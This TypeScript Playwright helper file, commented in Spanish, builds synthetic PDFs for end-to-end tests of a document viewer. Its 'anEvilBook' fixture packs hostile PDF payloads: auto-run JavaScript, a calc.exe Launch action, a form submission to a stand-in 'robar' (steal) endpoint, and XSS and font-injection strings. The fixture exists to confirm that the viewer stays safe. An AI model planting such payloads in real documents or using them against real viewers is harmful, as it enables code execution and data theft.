import { randomUUID } from 'node:crypto'

import type { APIRequestContext, Page } from '@playwright/test'

import { addDocument, joinObjects, waitUntilRead } from './documents'
import type { PickedFile } from './photos'
import { signIn, type Account } from './support'

interface BookPage {
  /** Lo que va detrás de «|» se escribe al final de la página. */
  text: string
  /** El código de los enlaces, formularios y demás cosas que lleva encima. */
  annotations?: readonly string[]
}

interface Book {
  pages: readonly BookPage[]
  /** Los capítulos, con la página en la que empieza cada uno. */
  chapters?: readonly (readonly [title: string, page: number])[]
  /** Una foto JPG que ocupa todas las páginas sin texto, como en un escaneado. */
  scan?: Buffer
  /** Más cosas en la raíz del documento. */
  root?: string
  /** Más cosas en la letra con la que está escrito. */
  font?: string
  /** Lo que pesa de más cada página. Con ello, no llegan todas con el principio del fichero. */
  weight?: number
}

const [ROOT, TREE, FONT, OUTLINE] = [1, 2, 3, 4]
const FIRST_PAGE = 5

/** Un PDF inventado, con índice, enlaces o páginas escaneadas. Nadie más tiene el mismo. */
export function aBook(name: string, book: Book): PickedFile {
  const { pages, chapters = [], scan, weight = 0, ...extra } = book
  const pageAt = (page: number) => FIRST_PAGE + (page - 1) * 2
  const firstChapter = pageAt(pages.length + 1)
  const scanAt = firstChapter + chapters.length
  const kids = pages.map((_, index) => `${pageAt(index + 1)} 0 R`).join(' ')
  const objects = new Map([
    [ROOT, `<< /Type /Catalog /Pages ${TREE} 0 R /Outlines ${OUTLINE} 0 R ${extra.root ?? ''} >>`],
    [TREE, `<< /Type /Pages /Count ${pages.length} /Kids [${kids}] >>`],
    [FONT, `<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica ${extra.font ?? ''} >>`],
    [OUTLINE, outlineRoot(firstChapter, chapters.length)],
    [scanAt, scan ? photo(scan) : '<< >>'],
  ])
  pages.forEach(({ text, annotations }, index) => {
    const at = pageAt(index + 1)
    objects.set(at, pageObject({ content: at + 1, scan: scanAt, annotations }))
    const drawn = text === '' ? 'q 595 0 0 842 0 0 cm /Scan Do Q' : write(text)
    objects.set(at + 1, stream(`${drawn} %${'-'.repeat(weight)}`))
  })
  chapters.forEach(([title, page], index) => {
    const next = index + 1 < chapters.length ? `/Next ${firstChapter + index + 1} 0 R` : ''
    const target = `/Parent ${OUTLINE} 0 R /Dest [${pageAt(page)} 0 R /Fit]`
    objects.set(firstChapter + index, `<< /Title (${title}) ${target} ${next} >>`)
  })
  const sorted = [...objects].sort(([one], [other]) => one - other)
  const body = [...sorted.map(([, object]) => object), `<< /Mark (${randomUUID()}) >>`]
  return { name, mimeType: 'application/pdf', buffer: joinObjects(body) }
}

function outlineRoot(first: number, count: number): string {
  if (count === 0) return '<< /Type /Outlines >>'
  return `<< /Type /Outlines /First ${first} 0 R /Last ${first + count - 1} 0 R /Count ${count} >>`
}

interface PageObject {
  content: number
  scan: number
  annotations?: readonly string[]
}

function pageObject({ content, scan, annotations = [] }: PageObject): string {
  const resources = `<< /Font << /F1 ${FONT} 0 R >> /XObject << /Scan ${scan} 0 R >> >>`
  return (
    `<< /Type /Page /Parent ${TREE} 0 R /MediaBox [0 0 595 842] /Resources ${resources} ` +
    `/Contents ${content} 0 R /Annots [${annotations.join(' ')}] >>`
  )
}

function stream(content: string): string {
  return `<< /Length ${content.length} >>\nstream\n${content}\nendstream`
}

function write(text: string): string {
  const [top = '', bottom = ''] = text.split('|').map((part) => part.replace(/[()\\]/g, '\\$&'))
  return `BT /F1 18 Tf 60 760 Td (${top}) Tj 0 -690 Td (${bottom}) Tj ET`
}

/** Lo que mide la que hace `scanOf`. */
const SCAN = { width: 1240, height: 1754 }

function photo(jpg: Buffer): string {
  return (
    `<< /Type /XObject /Subtype /Image /Width ${SCAN.width} /Height ${SCAN.height} ` +
    `/ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /DCTDecode /Length ${jpg.length} >>\n` +
    `stream\n${jpg.toString('latin1')}\nendstream`
  )
}

/** Una hoja con esas líneas, en una foto: solo las encuentra quien sepa leer imágenes. */
export async function scanOf(page: Page, lines: readonly string[]): Promise<Buffer> {
  const base64 = await page.evaluate(
    ({ lines, width, height }) => {
      const canvas = Object.assign(document.createElement('canvas'), { width, height })
      const brush = canvas.getContext('2d')!
      brush.fillStyle = '#fff'
      brush.fillRect(0, 0, width, height)
      brush.fillStyle = '#111'
      brush.font = '44px sans-serif'
      lines.forEach((line, index) => brush.fillText(line, 120, 200 + index * 90))
      return canvas.toDataURL('image/jpeg', 0.9).split(',')[1]!
    },
    { lines, ...SCAN },
  )
  return Buffer.from(base64, 'base64')
}

/** Con contraseña para abrirlo. Va solo la cerradura: nadie sabe cuál es. */
export function locked({ buffer, ...file }: PickedFile): PickedFile {
  const nonsense = 'ab'.repeat(32)
  const lock = `<< /Filter /Standard /V 1 /R 2 /O <${nonsense}> /U <${nonsense}> /P -4 >>`
  const body = buffer.toString('latin1')
  const ids = `/ID [<${nonsense}> <${nonsense}>]`
  const closed = body.replace('trailer\n<<', `trailer\n<< /Encrypt ${lock} ${ids}`)
  return { ...file, buffer: Buffer.from(closed, 'latin1') }
}

/** Algo que va encima de una página, cada cosa en su fila. */
export const annotation = (row: number, code: string) =>
  `<< /Type /Annot /Rect [60 ${660 - row * 45} 300 ${695 - row * 45}] /Border [0 0 2] ${code} >>`

/** Un enlace a otra página del mismo documento. */
export const aPageLink = (page: number, row = 0) =>
  annotation(row, `/Subtype /Link /Dest [${FIRST_PAGE + (page - 1) * 2} 0 R /Fit]`)

/** Todo lo que un PDF puede llevar para hacer algo por su cuenta. Si lo consigue, `window.hacked`. */
export function anEvilBook(name: string): PickedFile {
  const site = 'https://malo.example.invalid'
  const js = '<< /S /JavaScript /JS (window.hacked = 1; app.alert\\(1\\)) >>'
  const field = '/Subtype /Widget /T (campo) /F 4'
  const own = [
    `/Subtype /Link /A << /S /URI /URI (${site}/) >>`,
    '/Subtype /Link /A << /S /URI /URI (javascript:window.hacked=1) >>',
    `/Subtype /Link /A << /S /GoToR /F (${site}/otro.pdf) /D [0 /Fit] /NewWindow true >>`,
    '/Subtype /Link /A << /S /Launch /F (calc.exe) >>',
    `/Subtype /Link /A ${js}`,
    `${field} /FT /Tx /V (escribe) /AA << /K ${js} /Fo ${js} >>`,
    `${field} /FT /Btn /Ff 65536 /A << /S /SubmitForm /F (${site}/robar) >>`,
    `/Subtype /FileAttachment /FS << /Type /Filespec /F (nota.html) /EF << /F ${FIRST_PAGE + 1} 0 R >> >>`,
    `/Subtype /Text /Contents (<img src="${site}/x.png" onerror="window.hacked=1">)`,
  ]
  const annotations = own.map((code, row) => annotation(row, code))
  return aBook(name, {
    pages: [
      { text: '<img src=x onerror="window.hacked=1">', annotations },
      { text: 'La segunda hoja del documento', annotations: [aPageLink(1)] },
    ],
    root: `/OpenAction ${js} /AA << /WC ${js} >> /AcroForm << /Fields [] /NeedAppearances true >>`,
    font: '/FontMatrix [0.001 0 0 0.001 0 (0\\); window.hacked = 1; //)]',
  })
}

/** Hojas distintas, con su número. Con menos texto, el servidor las tomaría por escaneadas. */
export const numbered = (count: number) =>
  Array.from({ length: count }, (_, index) => ({
    text: `Hoja ${index + 1}, inventada para las pruebas`,
  }))

/** Lo sube y espera a que se pueda buscar en él. */
export async function addBook(own: APIRequestContext, name: string, book: Book) {
  const { id } = await addDocument(own, { title: name, file: aBook('manual.pdf', book) })
  await waitUntilRead(own, id)
  return id
}

export const button = (page: Page, name: string) => page.getByRole('button', { name, exact: true })
export const sheet = (page: Page, number: number) =>
  page.getByRole('region', { name: `Página ${number}`, exact: true })
export const pageNumber = (page: Page) => page.getByRole('textbox', { name: 'Página' })
export const loading = (page: Page) => page.getByText(/^Cargando…/)

export async function openViewer(page: Page, account: Account, id: string) {
  await page.goto(`/documentos/${id}/ver`)
  await signIn(page, account)
}

export async function goTo(page: Page, number: number) {
  await pageNumber(page).fill(String(number))
  await pageNumber(page).press('Enter')
}
